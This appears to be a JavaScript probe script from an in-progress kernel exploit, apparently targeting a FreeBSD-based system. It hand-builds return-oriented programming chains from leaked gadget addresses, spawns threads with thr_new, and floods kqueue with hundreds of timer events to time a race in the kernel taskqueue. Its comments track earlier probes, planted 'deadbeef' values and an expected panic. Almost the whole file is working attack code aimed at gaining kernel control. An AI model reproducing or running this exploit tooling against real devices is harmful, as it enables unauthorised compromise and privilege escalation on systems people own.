// probe159 — measure the victim completion with a much denser burst.
//
// probe157 landed its deletes where intended (wake D+172 us, benign delete
// D+321 us, deadbeef binds from D+473 us) but the oracle was empty and no
// panic fired.  That leaves two possibilities:
//
//   a) the HPET callback is still processing the 768-decoy stream when the
//      deletes run, so every delete cancels a timer that has not enqueued
//      yet; or
//   b) there is no taskqueue backlog, so the victim task ran before the
//      first delete.
//
// This probe removes the deletes entirely and has the helper block in
// kevent(K) instead.  The first victim task that runs activates its knote
// and wakes the GET; the stamp after the GET is the victim's task completion
// time.  Compare it with D = arm_time + 4.8 ms and with the decoy arm end.
//
// probe158 measured th2-D = +96 us with a 1.79 us deadline interval: the
// worker drains faster than that, so there is no backlog.  This probe uses
// the densest safe schedule: slope 1.5 us (> the 0.6-0.82 us attach rate,
// so every insert is a head insert) gives a ~0.7-0.9 us enqueue interval,
// below the measured worker rate, and 8 ticklers add contention.
//
//   h2 - D small (< 0.5 ms)   -> still no backlog.
//   h2 - D large (ms)         -> the victim is queued; use that completion
//                                time to place the deletes in probe160.
//
// The event ident in ev2 also confirms which victim ran first.
const P158_NDEC = 768;
const P158_NVIC = 5;
const P158_NTICK = 12;
const P158_SLOPE_NS = 1500;
const P158_C_NS = 4800000;
const P158_VIC_NS = 4800000;
const P158_GET_NS = 100000000;   // 100 ms GET timeout
const P158_MAIN_NS = 150000000;  // main chain waits 150 ms
const P158_PARK_NS = 100000000000;
const P158_DEC_ID0 = 0x1000;
const P158_VIC_ID0 = 0x3000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac_ns = (ns) => (BigInt(ns) * US) / 1000000000n;
  const ts_ns = (ns) => {
    const p = m(16);
    write64(p + 0, BigInt(Math.floor(ns / 1000000000)));
    write64(p + 8, BigInt(ns % 1000000000));
    return p;
  };
  const chAt = (base, i, ident, filter, flags, fflags, data, udata) => {
    const p = base + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };
  const slot = (off) => backing + RESULT_OFF + off;
  const kSlot = slot(0x500);
  const kdSlot = slot(0x508);
  const getRet = slot(0x600);

  const tsGet = ts_ns(P158_GET_NS);
  const tsMain = ts_ns(P158_MAIN_NS);
  const tsPark = ts_ns(P158_PARK_NS);

  const decTs = m(P158_NDEC * 16);
  const decCh = m(P158_NDEC * 0x20);
  for (let i = 0; i < P158_NDEC; i++) {
    const ns = P158_C_NS - P158_SLOPE_NS * i;
    write64(decTs + i * 16 + 0, 0n);
    write64(decTs + i * 16 + 8, frac_ns(ns));
    chAt(decCh, i, P158_DEC_ID0 + i, -15, 0x1 | 0x10, 0, decTs + i * 16, 0);
  }

  const vicTs = m(P158_NVIC * 16);
  const vicCh = m(P158_NVIC * 0x20);
  for (let j = 0; j < P158_NVIC; j++) {
    write64(vicTs + j * 16 + 0, 0n);
    write64(vicTs + j * 16 + 8, frac_ns(P158_VIC_NS));
    chAt(vicCh, j, P158_VIC_ID0 + j, -15, 0x1 | 0x10, 0, vicTs + j * 16, 0);
  }

  const ev2 = m(8 * 0x20);
  const stamps = {};
  for (const name of ['m1', 'm2', 'h1', 'h2']) stamps[name] = m(16);
  const stampCall = (buf) => [
    t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, buf, t.syscall_wrapper,
  ];

  // ---- helper: arm, then block on K and stamp the first completion -------
  const hst = m(0x800);
  const hparam = m(0x68);
  const htl = m(0x40);
  const hct = m(8);
  const hpt = m(8);
  const hH = hst + 0x400;
  const hb = [];
  const B = (x) => hb.push(x);

  B(t.pop_rax);
  B(t.ret);
  B(t.pop_rdi); B(kSlot); B(MOV_EDI);
  B(t.pop_rsi); B(vicCh);
  B(t.pop_rdx); B(P158_NVIC);
  B(t.pop_rcx); B(0);
  B(t.pop_r8); B(0);
  B(t.pop_r9); B(0);
  B(KEVENT);
  for (const w of stampCall(stamps.h1)) B(w);
  // blocking GET on K: the first victim task activates its knote
  B(t.pop_rdi); B(kSlot); B(MOV_EDI);
  B(t.pop_rsi); B(0);
  B(t.pop_rdx); B(0);
  B(t.pop_rcx); B(ev2);
  B(t.pop_r8); B(1);
  B(t.pop_r9); B(tsGet);
  B(KEVENT);
  B(t.pop_rdi); B(getRet); B(t.store_rax);
  for (const w of stampCall(stamps.h2)) B(w);
  const park = hb.length;
  const parkSeq = park + 2;
  B(t.pop_rsp); B(hH + parkSeq * 8);
  B(t.pop_rax); B(240);
  B(t.pop_rdi); B(tsPark);
  B(t.pop_rsi); B(0);
  B(t.syscall_wrapper);
  B(t.pop_rsp); B(hH + parkSeq * 8);

  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(hparam + 0x00, t.pop_rax);
  write64(hparam + 0x10, hst);
  write64(hparam + 0x18, 0x400);
  write64(hparam + 0x20, htl);
  write64(hparam + 0x30, hct);
  write64(hparam + 0x38, hpt);

  // ---- ticklers ----------------------------------------------------------
  const tickers = [];
  for (let k = 0; k < P158_NTICK; k++) {
    const st = m(0x600);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x300;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0);
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0);
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x300);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    tickers.push({ st, H, param });
  }
  for (const th of tickers) write64(th.H + 16 + 8, kdSlot);

  // ---- main chain --------------------------------------------------------
  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  calls.push({ raw: [KQUEUE, t.pop_rdi, kdSlot, t.store_rax], tag: 'kqd' });
  calls.push({ raw: [KQUEUE, t.pop_rdi, kSlot, t.store_rax], tag: 'kq' });

  for (let k = 0; k < P158_NTICK; k++)
    calls.push({ address: THR_NEW, args: [tickers[k].param, 0x68], tag: 'thr' + k });

  calls.push({ address: THR_NEW, args: [hparam, 0x68], tag: 'helper' });
  calls.push({ raw: stampCall(stamps.m1), tag: 'tm1' });

  const decSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kdSlot, MOV_EDI,
      t.pop_rsi, decCh,
      t.pop_rdx, P158_NDEC,
      t.pop_rcx, 0,
      t.pop_r8, 0,
      t.pop_r9, 0,
      KEVENT,
      t.pop_rdi, decSlot, t.store_rax,
    ],
    tag: 'dec',
  });
  calls.push({ raw: stampCall(stamps.m2), tag: 'tm2' });

  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsMain, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'mainwait',
  });

  const outputs = [
    { tag: 'ev2', addr: ev2, length: 64 },
    { tag: 'getret', addr: getRet, length: 8 },
    { tag: 'tm1', addr: stamps.m1, length: 16 },
    { tag: 'tm2', addr: stamps.m2, length: 16 },
    { tag: 'th1', addr: stamps.h1, length: 16 },
    { tag: 'th2', addr: stamps.h2, length: 16 },
  ];
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
